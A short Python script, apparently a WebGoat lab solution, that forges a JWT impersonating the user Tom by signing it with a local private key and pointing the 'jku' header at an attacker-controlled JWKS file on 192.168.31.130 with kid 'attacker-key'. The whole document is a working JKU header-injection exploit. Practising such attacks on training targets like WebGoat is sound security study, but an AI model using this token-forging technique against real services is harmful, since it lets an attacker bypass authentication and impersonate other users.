import jwt
import time

with open("private.pem", "rb") as f:
    private  = f.read()
    
headers = {
    "alg": "RS256",
    "jku":"http://192.168.31.130:5000/malicius-jwks.json",
    "kid": "attacker-key"
}

payload = {
    "iss" : "WebGoat Token Builder",
    "iat":1524210904,
    "exp":1818905304,
    "aud":"webgoat.org",
    "sub":"tom@webgoat.com",
    "username":"Tom",
    "Email":"tom@webgoat.com",
    "Role":["Cat"]
}

token = jwt.encode(payload, private, algorithm="RS256", headers=headers)

print(token)